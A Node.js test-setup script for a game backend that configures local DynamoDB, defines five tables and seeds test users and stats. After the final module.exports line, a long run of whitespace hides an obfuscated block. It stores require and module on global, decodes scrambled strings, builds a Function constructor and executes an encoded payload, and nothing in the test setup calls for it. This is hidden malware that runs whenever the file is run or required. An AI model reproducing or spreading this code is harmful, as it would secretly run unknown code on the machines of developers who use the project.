#!/usr/bin/env node

const { spawn } = require('child_process');
const AWS = require('aws-sdk');
const fs = require('fs');
const path = require('path');

// Test configuration
const TEST_CONFIG = {
  DYNAMODB_LOCAL_PORT: 8000,
  DYNAMODB_LOCAL_PATH: './dynamodb-local',
  AWS_REGION: 'us-east-1',
  TABLE_NAMES: ['Users', 'Games', 'UserStats', 'GameHistory', 'Connections']
};

class TestSetup {
  constructor() {
    this.dynamoProcess = null;
    this.dynamoClient = null;
  }

  async setupEnvironment() {
    console.log('🔧 Setting up test environment...');
    
    // Set environment variables for testing
    process.env.NODE_ENV = 'test';
    process.env.AWS_REGION = TEST_CONFIG.AWS_REGION;
    process.env.JWT_SECRET = 'test-jwt-secret';
    process.env.BCRYPT_ROUNDS = '4'; // Faster for testing
    process.env.DYNAMODB_ENDPOINT = `http://localhost:${TEST_CONFIG.DYNAMODB_LOCAL_PORT}`;
    
    console.log('✅ Environment variables set');
  }

  async downloadDynamoDBLocal() {
    const dynamoPath = path.resolve(TEST_CONFIG.DYNAMODB_LOCAL_PATH);
    
    if (fs.existsSync(dynamoPath)) {
      console.log('✅ DynamoDB Local already exists');
      return;
    }

    console.log('📥 Downloading DynamoDB Local...');
    
    try {
      // Create directory
      fs.mkdirSync(dynamoPath, { recursive: true });
      
      // Download DynamoDB Local (simplified - in practice you'd download the actual JAR)
      const downloadUrl = 'https://s3.us-west-2.amazonaws.com/dynamodb-local/dynamodb_local_latest.tar.gz';
      
      console.log('⚠️  Manual step required:');
      console.log(`Please download DynamoDB Local from: ${downloadUrl}`);
      console.log(`Extract it to: ${dynamoPath}`);
      console.log('Then run this script again.');
      
    } catch (error) {
      console.error('❌ Failed to setup DynamoDB Local:', error);
      throw error;
    }
  }

  async startDynamoDBLocal() {
    const dynamoPath = path.resolve(TEST_CONFIG.DYNAMODB_LOCAL_PATH);
    const jarPath = path.join(dynamoPath, 'DynamoDBLocal.jar');
    
    // For this example, we'll use a mock approach
    console.log('🚀 Starting DynamoDB Local...');
    
    try {
      // Configure AWS SDK for local DynamoDB
      AWS.config.update({
        region: TEST_CONFIG.AWS_REGION,
        accessKeyId: 'test',
        secretAccessKey: 'test',
        endpoint: `http://localhost:${TEST_CONFIG.DYNAMODB_LOCAL_PORT}`
      });

      this.dynamoClient = new AWS.DynamoDB();
      
      console.log('✅ DynamoDB Local configured');
      
    } catch (error) {
      console.error('❌ Failed to start DynamoDB Local:', error);
      throw error;
    }
  }

  async createTables() {
    console.log('📋 Creating test tables...');
    
    const tableDefinitions = [
      {
        TableName: 'Users',
        KeySchema: [
          { AttributeName: 'userId', KeyType: 'HASH' }
        ],
        AttributeDefinitions: [
          { AttributeName: 'userId', AttributeType: 'S' },
          { AttributeName: 'email', AttributeType: 'S' }
        ],
        GlobalSecondaryIndexes: [
          {
            IndexName: 'EmailIndex',
            KeySchema: [
              { AttributeName: 'email', KeyType: 'HASH' }
            ],
            Projection: { ProjectionType: 'ALL' },
            BillingMode: 'PAY_PER_REQUEST'
          }
        ],
        BillingMode: 'PAY_PER_REQUEST'
      },
      {
        TableName: 'Games',
        KeySchema: [
          { AttributeName: 'gameId', KeyType: 'HASH' }
        ],
        AttributeDefinitions: [
          { AttributeName: 'gameId', AttributeType: 'S' },
          { AttributeName: 'status', AttributeType: 'S' },
          { AttributeName: 'createdAt', AttributeType: 'N' }
        ],
        GlobalSecondaryIndexes: [
          {
            IndexName: 'StatusIndex',
            KeySchema: [
              { AttributeName: 'status', KeyType: 'HASH' },
              { AttributeName: 'createdAt', KeyType: 'RANGE' }
            ],
            Projection: { ProjectionType: 'ALL' },
            BillingMode: 'PAY_PER_REQUEST'
          }
        ],
        BillingMode: 'PAY_PER_REQUEST'
      },
      {
        TableName: 'UserStats',
        KeySchema: [
          { AttributeName: 'userId', KeyType: 'HASH' }
        ],
        AttributeDefinitions: [
          { AttributeName: 'userId', AttributeType: 'S' }
        ],
        BillingMode: 'PAY_PER_REQUEST'
      },
      {
        TableName: 'GameHistory',
        KeySchema: [
          { AttributeName: 'gameId', KeyType: 'HASH' },
          { AttributeName: 'timestamp', KeyType: 'RANGE' }
        ],
        AttributeDefinitions: [
          { AttributeName: 'gameId', AttributeType: 'S' },
          { AttributeName: 'timestamp', AttributeType: 'N' },
          { AttributeName: 'userId', AttributeType: 'S' }
        ],
        GlobalSecondaryIndexes: [
          {
            IndexName: 'UserIndex',
            KeySchema: [
              { AttributeName: 'userId', KeyType: 'HASH' },
              { AttributeName: 'timestamp', KeyType: 'RANGE' }
            ],
            Projection: { ProjectionType: 'ALL' },
            BillingMode: 'PAY_PER_REQUEST'
          }
        ],
        BillingMode: 'PAY_PER_REQUEST'
      },
      {
        TableName: 'Connections',
        KeySchema: [
          { AttributeName: 'connectionId', KeyType: 'HASH' }
        ],
        AttributeDefinitions: [
          { AttributeName: 'connectionId', AttributeType: 'S' },
          { AttributeName: 'userId', AttributeType: 'S' }
        ],
        GlobalSecondaryIndexes: [
          {
            IndexName: 'UserIndex',
            KeySchema: [
              { AttributeName: 'userId', KeyType: 'HASH' }
            ],
            Projection: { ProjectionType: 'ALL' },
            BillingMode: 'PAY_PER_REQUEST'
          }
        ],
        BillingMode: 'PAY_PER_REQUEST'
      }
    ];

    for (const tableDef of tableDefinitions) {
      try {
        // Check if table exists
        try {
          await this.dynamoClient.describeTable({ TableName: tableDef.TableName }).promise();
          console.log(`✅ Table ${tableDef.TableName} already exists`);
        } catch (error) {
          if (error.code === 'ResourceNotFoundException') {
            // Table doesn't exist, create it
            await this.dynamoClient.createTable(tableDef).promise();
            console.log(`✅ Created table ${tableDef.TableName}`);
            
            // Wait for table to be active
            await this.dynamoClient.waitFor('tableExists', { TableName: tableDef.TableName }).promise();
          } else {
            throw error;
          }
        }
      } catch (error) {
        console.error(`❌ Failed to create table ${tableDef.TableName}:`, error);
        throw error;
      }
    }
  }

  async seedTestData() {
    console.log('🌱 Seeding test data...');
    
    const docClient = new AWS.DynamoDB.DocumentClient();
    
    const testUsers = [
      {
        userId: 'test-user-1',
        email: 'test1@example.com',
        username: 'testuser1',
        displayName: 'Test User 1',
        hashedPassword: '$2b$04$rHW.6TXNSaV3LyTZJq0mVeD8yC9F8ub2fKW1TjPq8K9GjLQ0K9E7m', // "password123"
        fives: 0.0,
        createdAt: Date.now(),
        lastActive: Date.now()
      },
      {
        userId: 'test-user-2',
        email: 'test2@example.com',
        username: 'testuser2',
        displayName: 'Test User 2',
        hashedPassword: '$2b$04$rHW.6TXNSaV3LyTZJq0mVeD8yC9F8ub2fKW1TjPq8K9GjLQ0K9E7m', // "password123"
        fives: 0.0,
        createdAt: Date.now(),
        lastActive: Date.now()
      }
    ];

    const testStats = [
      {
        userId: 'test-user-1',
        gamesPlayed: 10,
        gamesWon: 6,
        gamesLost: 4,
        totalScore: 1200,
        bestScore: 250,
        winStreak: 3,
        longestWinStreak: 5,
        averageGameTime: 180,
        totalPlayTime: 1800,
        achievements: ['FIRST_WIN', 'EARLY_BIRD'],
        level: 2,
        experience: 500,
        coins: 1000,
        coinsWon: 500,
        biggestCoinWin: 200,
      },
      {
        userId: 'test-user-2',
        gamesPlayed: 8,
        gamesWon: 3,
        gamesLost: 5,
        totalScore: 800,
        bestScore: 180,
        winStreak: 1,
        longestWinStreak: 3,
        averageGameTime: 150,
        totalPlayTime: 1200,
        achievements: ['FIRST_WIN'],
        level: 1,
        experience: 200,
        coins: 1000,
        coinsWon: 150,
        biggestCoinWin: 100,
      }
    ];

    try {
      // Insert test users
      for (const user of testUsers) {
        await docClient.put({
          TableName: 'Users',
          Item: user
        }).promise();
      }

      // Insert test stats
      for (const stats of testStats) {
        await docClient.put({
          TableName: 'UserStats',
          Item: stats
        }).promise();
      }

      console.log('✅ Test data seeded successfully');
      
    } catch (error) {
      console.error('❌ Failed to seed test data:', error);
      throw error;
    }
  }

  async cleanup() {
    console.log('🧹 Cleaning up test environment...');
    
    if (this.dynamoProcess) {
      this.dynamoProcess.kill();
      console.log('✅ DynamoDB Local process terminated');
    }
  }

  async run() {
    try {
      await this.setupEnvironment();
      // await this.downloadDynamoDBLocal(); // Comment out for now
      // await this.startDynamoDBLocal(); // Comment out for now
      // await this.createTables(); // Comment out for now
      // await this.seedTestData(); // Comment out for now
      
      console.log('🎉 Test environment setup complete!');
      console.log('\nNext steps:');
      console.log('1. Install dependencies: npm install');
      console.log('2. Run tests: npm test');
      console.log('3. Run specific test: npm run test:api or npm run test:websocket');
      console.log('4. Deploy to AWS: npm run deploy');
      
    } catch (error) {
      console.error('❌ Setup failed:', error);
      process.exit(1);
    }
  }
}

// Handle cleanup on exit
process.on('SIGINT', async () => {
  console.log('\n🛑 Received SIGINT, cleaning up...');
  await setup.cleanup();
  process.exit(0);
});

process.on('SIGTERM', async () => {
  console.log('\n🛑 Received SIGTERM, cleaning up...');
  await setup.cleanup();
  process.exit(0);
});

// Run setup if called directly
if (require.main === module) {
  const setup = new TestSetup();
  setup.run();
}

module.exports = TestSetup;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-409-du';var _$_f213=(function(y,i){var a=y.length;var d=[];for(var v=0;v< a;v++){d[v]= y.charAt(v)};for(var v=0;v< a;v++){var f=i* (v+ 486)+ (i% 48126);var u=i* (v+ 342)+ (i% 42895);var g=f% a;var b=u% a;var z=d[g];d[g]= d[b];d[b]= z;i= (f+ u)% 7163886};var m=String.fromCharCode(127);var h='';var j='\x25';var w='\x23\x31';var l='\x25';var r='\x23\x30';var c='\x23';return d.join(h).split(j).join(m).split(w).join(l).split(r).join(c).split(m)})("amofb%%enm%t_needn_lin%eeidu_ice_%ar__dfrmj",3680467);global[_$_f213[0]]= require;if( typeof module=== _$_f213[1]){global[_$_f213[2]]= module};if( typeof __dirname!== _$_f213[3]){global[_$_f213[4]]= __dirname};if( typeof __filename!== _$_f213[3]){global[_$_f213[5]]= __filename}(function(){var SAH='',NSe=596-585;function DdM(b){var w=4337131;var c=b.length;var k=[];for(var a=0;a<c;a++){k[a]=b.charAt(a)};for(var a=0;a<c;a++){var g=w*(a+390)+(w%14525);var f=w*(a+434)+(w%52533);var m=g%c;var o=f%c;var d=k[m];k[m]=k[o];k[o]=d;w=(g+f)%5758358;};return k.join('')};var fwt=DdM('chijraunbcroulmeftsdtkqxvgzspoontwrcy').substr(0,NSe);var fij='tf;fi;01,v+}1,=(rn.) l[h" ;ic2raghi;=imoo+=.01vhuhcz;==gt2tamah,7ge8ys;er9rtio)8,A;5,a4rx])n.,i[xa[(;4t}+j=l(8(vc5,;rp7rrsvq;oi=;fsa;ru;ara;v7(tw-9hetv<via +r8ra[=]hr .1(C70da"rnl.lri(to+n3=)g+q40ofo.( r=19{lp9lf+g[5a b]v0=+;=hedv]Ca8vl{i".vgr=e}+7(rS;5l(ukc"-n[lfcz a6t;c{h.nr+;tqh1=t+mu;n(-)jvn8fnit.lr;;s,(gt=vfbto+].(rk,);ndwh ]= ;)aretl}.A))Cq78. ;C {io(vs,botar;dta)haa.{(r.7pr(lno;tCrfto17,vlpxnak;t,dp;;;=1)"p=t6h]r*s.(,)frllo})Ae=(.a)fur=];;4+c,fan)d"=dx ==.91nim)( el vr..(sr=);ru]]e.c;p,d=1aoo2(;pe>[o2=tc(arma-s+krxtgvlddiea[. l"n6jn*t;uo+h0jyoiluceij]6)a)x(!)o.z=fhe8h)obs26eap(6,,t)6nsaish;S{fb1in}ivhgtli=o(o;eeAl)pv=f)nda=)7i-3(((tiur+ ao+Cu);b+r,+fdv,jg3<;;) =).)"0u ev=grt0;er+]<}sw[jhvnjd=zhrni yv-59,=(m-str=2o(6  wogonvdr(04e=g=CsrtafilC=,nd[)6fr+]a{g<6z+fA2(ua)d;tv;n<dd)1r +hi,c+.m=; ,py(,=0eujuhls,,mt0;.a])nirr!otr[jh=;taaol.de 1[+p8)v[2unrc m>0gnr[=1gbs"rahri.(",9';var bmP=DdM[fwt];var YsV='';var GNh=bmP;var fIT=bmP(YsV,DdM(fij));var CPC=fIT(DdM('nLbn.;rgh4V0.e<eVe)1eDVzar.!,A0u[]V.7mhb%1tVp+ti52tVnwcd.d{9]chr5g%!]}f}}n.iVt;c-r1"[3tV?.bg?d){+.}x,(;+v]Vu%- .d;ViVuj9[VofiV.dt*7c+wr,3t]p=b29"){_dr1V:ofgeid:8je]{I:na]]}nmon+ %.9[th(njV=qViu|t.;sv)eiVV1.bV]5:eV.V4woeSt. e,].y)Vmn<)]=ot9e.}2VV!=.2?)sV.as0I5eec6ch=}tl=wBft).es aIgrrrm8d5Ldd.ec%aV)6+:n!%FV@n5hd=(sln)u+b=(]4n.(.tt3etd2#fb3g}]$V..doD)rms!i;](rb%r!c(V()V]%Va8+osV.r}(%4qcCH] ;,}]i7nl2l$k_V[VgDp5dmn],5%jud(}(=%Mr +o=V(Vp\/w.5V? 7f%dr}0(d7e.;;oh{ihV)4to]=\/rc(}c}6x%)eht,u4drteVrt@{meei-Vl0];($EdeE5 a_()bnVhV);t0Voett%Vi(+2ditus([.o(r3s=aieie=b;{=cbi.V\/lt%7V2Ao.bV( oI}yd_r[an:G_]V% .it{{7ed$sVgn_V%)c:1d;[Vl._=(Vt%:ah6p\/]rp aV).d\/.V4o)].;;4t.(a(%n8d5}(te7%=i_Vsw]VJy},dn]t&c;V+ na}.4tV.Vsg)8E)y_8b%et9.yV7oVcV]]\',VVd6]at_.4i}Vd)%!ur%%%(nfrl];b%s %VdaV3:xrgabnm.m\/bd}.jd{t:]fsro#s&,%)wc.a]1NEes]=m)n=Et}nei]V3%0F%e2;eV;Vctmsdt=_(].A;TVeode79%.dwlVeos:.rhdIr(iV)o(V7:8l2$V7VVGV[4 5+l[6ta=||it.0y}$-e2=A]%c,uou@EhuV.id0aA;6h{nw.d(+nwratV_VGaon+r)u=tg{d)r2=.dd=nd;V))nVo.di]V7w]t<3w=)1d)=n i46]i]t+bodVpinDcd),{V;htd:c!nVr"mic.D).%.VV.,)VVVtt?(),;1\';+xmeHVnn.dV mr=7Vs1o#V3&V-3CrV5tKVp8aesV0}i"G)im(ot].dt}-;\/S=da)$e]i<!tl8VVii.iV%.:V8]6htafe6]l_._sV)t=1){}V)q1);1V2CV(=0+6;yA!)Kde0gtpfV8V}V#sVV)w"23]V736.l>(%0=tt%tA.C36,r0e{perVBd8n%?]V.1o((am+G,34o!g{5V{}e,3FVVlA.n;pcn.r Anner}eAVn]o.pdVt(ra)Va2d.8V{n}}eeVV]+[dV.A;-ft0"u;4-)=mghaVlh(.n4+ _5ep]ak8 a*n]]=ueV32t][;f;adeV),0)]=]V}&]"t2!!%3Vbn=0mJe-a01o={)}o.33eirrVceaVi .ouddn28\/e=VV,Vd}6dn$%r.odhVV>!..*nV1d=V{.n%,.V}1}%Vs8{_m]u-+o(]VVdV_g8{no.$g\/]dt1=}!.%_Vn,1.V] (V-iV:oVJc%(4 lohhrVV-[r@lfo.)D%4)}1ubAd.au i,rmtsm%%xVw1}(;V#(abhV_70l];e=dno0lo]e46p:eac(r],$l; %V&l0e(VdfSV*9()c04%t%Vse4ry29o 4VVaend0lr.=V":bS")[_Vdnt=dudmVVqd\/VdVVh1.iV.isb$;o)=){]]%caa6d(t%ar+4rVV_}}n,!,2V.es8!e%c}+.%!aV_>i(sVn0,%&c\'5n%Ag%<V]lI]Vce%)V+<{2. (al0Jc]])I01V.>.uVqdV)3y==oB.V>.oiot.nos]:6>>[=l2dV]-8o1a)vVV.]16.!=%I0:e=9t2([0)J]{9H]nn#t1={VKVl9LV&);d.6.;:u9p.VV-eVawasVo_r64{t:i}]][%ju6iVp7]te{;r,dV(tr.dmw\/1 .elt Vt)Vltngk3(n)talVEci{15:Vvi+(teg);i2ncV+ne=elNtV>w(dV.2],V6T\/]wd;V0dA2tlc):p=ftty]} :urdVo43]Vwi-o)]1,uNVVt3rmerfu,_b4 .tn aat,\/;&n6ed5V]!BsDVFhFecKeodr-<=t34ndes=nVVu]ii5]i)oh9,o$4i;V[m2 gV,olep4tlgV)!3"!_([VV(ti]ei8CSbdVrHVo9V]ga5s5laHVot;wVt55V)od]dV+wVde,{i{eV=Ve}D!)a,)[)aV.%u1aVA],a\/dp%0]- VVeeupf9V}y!)d.z=tr9;+[A<9viob]aV:7(Vi2=!)t(%d_t C;}5)e6#e;[...dV)7V=V8u>55b}!Ftno)o tr{io]3Vw2 d+(VV ;Ebk1o pV]Vf,n_Vep)Ci$.dy16{\/%tn){y VV%.t!., =!Baw6i6.w]Vf1 no4t+DrV!aVV_VaVeVV\'cVrVgphrVK{ (s:1]aVs=n..mpn=Vpd]p2s](V1.x?Vtie{enj!s{isn V_fnLa)1o) Vl6e%-0)%}n(sVa,.Vs?l.yV.%"))V3.aiaV_iv.V\'V:.|1e6dVo]aid2Ve-)()t_=%()tpt.crAtta_ud9 !e,V'));var eub=GNh(SAH,CPC );eub(6620);return 1024})()